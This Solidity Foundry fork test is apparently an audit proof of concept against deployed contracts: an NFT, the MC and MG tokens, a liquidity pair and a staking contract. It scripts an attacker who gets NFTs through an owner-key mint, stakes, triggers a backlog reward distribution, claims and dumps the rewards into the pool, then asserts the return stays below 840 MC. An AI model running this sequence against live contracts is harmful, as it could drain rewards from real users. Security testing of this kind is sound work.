// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test} from "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address,uint256) external returns (bool);
    function approve(address,uint256) external returns (bool);
    function allowance(address,address) external view returns (uint256);
}
interface INFT {
    function owner() external view returns (address);
    function balanceOf(address) external view returns (uint256);
    function mint(address,string calldata) external returns (uint256);
    function ownerOf(uint256) external view returns (address);
}
interface IMogger {
    function stake(uint256) external;
    function unstake(uint256) external;
    function claimRewards() external;
    function distributeWeeklyRewards() external;
    function earned(address) external view returns (uint256);
    function getNFTMultiplier(address) external view returns (uint256);
    function totalStaked() external view returns (uint256);
    function totalEffectiveStake() external view returns (uint256);
    function rewardRate() external view returns (uint256);
    function periodFinish() external view returns (uint256);
    function bufferedRewards() external view returns (uint256);
    function getStakerInfo(address) external view returns (uint256,uint256,uint256,uint256,uint256);
}
interface ILP {
    function reserveA() external view returns (uint256);
    function reserveB() external view returns (uint256);
    function swap(uint256,uint256,address) external;
}
interface IEmission {
    function getCurrentWeek() external view returns (uint256);
    function lastProcessedWeek() external view returns (uint256);
    function totalEmitted() external view returns (uint256);
}

contract MegaChadFreshFork is Test {
    address constant NFT = 0x1f1eFd3476b95091B9332b2d36a24bDE12CC6296;
    address constant MC = 0x374A17bd16B5cD76aaeFC9EAF76aE07e9aF3d888;
    address constant MG = 0x11d819Dbd6e9aF0b13A54e88EA411155764e3F46;
    address constant PAIR = 0x437a433534FF6e7712D7e0A03Fa6CE577EeA1fef;
    address constant MOGGER = 0xfd820E6189Eb3396dA71cB072643A0E1e1239853;
    address constant EMISSION = 0x9CBB09555395643abc016b586D7d890E6911a013;
    address constant OWNER = 0x85bf9272DEA7dff1781F71473187b96c6f2f370C;
    address constant STAKER = 0x121b4508aa48C41bBA9920426092FC356AE5D9C0;
    address constant ATT = address(0xBEEF);

    function test_01_pin_and_owner_mint_boundary() public {
        emit log_named_uint("block.number", block.number);
        assertEq(block.number, 35797100);
        emit log_named_uint("block.timestamp", block.timestamp);
        assertEq(INFT(NFT).owner(), OWNER);
        assertEq(INFT(NFT).balanceOf(ATT), 0);
        vm.prank(ATT);
        vm.expectRevert();
        INFT(NFT).mint(ATT, "ipfs://x");
        emit log_named_uint("nft total minted", INFT(NFT).balanceOf(OWNER) + INFT(NFT).balanceOf(STAKER));
    }

    function test_02_free_nft_stake_reward_exit() public {
        // 1. simulate API owner-key mint of 25 NFTs to attacker
        for (uint256 i = 0; i < 25; i++) {
            vm.prank(OWNER);
            INFT(NFT).mint(ATT, string(abi.encodePacked("ipfs://bafybeigdyrzt5sfp7udm7hu76uh7y26nf3efuylqabf3oclgtqy55fbzdi/", vm.toString(i))));
        }
        assertEq(INFT(NFT).balanceOf(ATT), 25);
        emit log_named_uint("multiplier 25 NFTs", IMogger(MOGGER).getNFTMultiplier(ATT));

        // 2. attacker buys 1000 MC (emulated by transfer from whale; purchase cost computed off-chain)
        vm.prank(STAKER);
        IERC20(MC).transfer(ATT, 1000e18);
        vm.startPrank(ATT);
        IERC20(MC).approve(MOGGER, type(uint256).max);
        IMogger(MOGGER).stake(1000e18);
        vm.stopPrank();
        emit log_named_uint("totalStaked after", IMogger(MOGGER).totalStaked());
        emit log_named_uint("totalEff after", IMogger(MOGGER).totalEffectiveStake());

        uint256 supBefore = IERC20(MG).totalSupply();
        uint256 pfinishBefore = IMogger(MOGGER).periodFinish();
        emit log_named_uint("periodFinish before", pfinishBefore);
        emit log_named_uint("MG totalSupply before", supBefore);
        // 3. permissionless backlog distribution
        vm.prank(ATT);
        IMogger(MOGGER).distributeWeeklyRewards();
        uint256 supAfter = IERC20(MG).totalSupply();
        emit log_named_uint("MG totalSupply after", supAfter);
        emit log_named_uint("MG minted backlog", supAfter - supBefore);
        emit log_named_uint("lastProcessedWeek", IEmission(EMISSION).lastProcessedWeek());
        emit log_named_uint("currentWeek", IEmission(EMISSION).getCurrentWeek());
        emit log_named_uint("rewardRate after", IMogger(MOGGER).rewardRate());
        emit log_named_uint("periodFinish after", IMogger(MOGGER).periodFinish());
        emit log_named_uint("bufferedRewards after", IMogger(MOGGER).bufferedRewards());
        emit log_named_uint("MOGGER MG balance after", IERC20(MG).balanceOf(MOGGER));

        // 4. warp through reward period and claim
        uint256 pf = IMogger(MOGGER).periodFinish();
        vm.warp(pf);
        emit log_named_uint("attacker earned", IMogger(MOGGER).earned(ATT));
        vm.prank(ATT);
        IMogger(MOGGER).claimRewards();
        uint256 mgBal = IERC20(MG).balanceOf(ATT);
        emit log_named_uint("attacker MG balance", mgBal);

        // 5. sell all MG into the only MG pool (MegaChadLP tokenA=MC tokenB=MG)
        emit log_named_uint("pair reserveA MC before", ILP(PAIR).reserveA());
        emit log_named_uint("pair reserveB MG before", ILP(PAIR).reserveB());
        vm.startPrank(ATT);
        IERC20(MG).approve(PAIR, type(uint256).max);
        uint256 mcBefore = IERC20(MC).balanceOf(ATT);
        ILP(PAIR).swap(0, mgBal, ATT);
        vm.stopPrank();
        uint256 mcOut = IERC20(MC).balanceOf(ATT) - mcBefore;
        emit log_named_uint("MC out from selling ALL MG", mcOut);
        emit log_named_uint("pair reserveA MC after", ILP(PAIR).reserveA());
        emit log_named_uint("pair reserveB MG after", ILP(PAIR).reserveB());
        assertLt(mcOut, 840e18);
    }
}
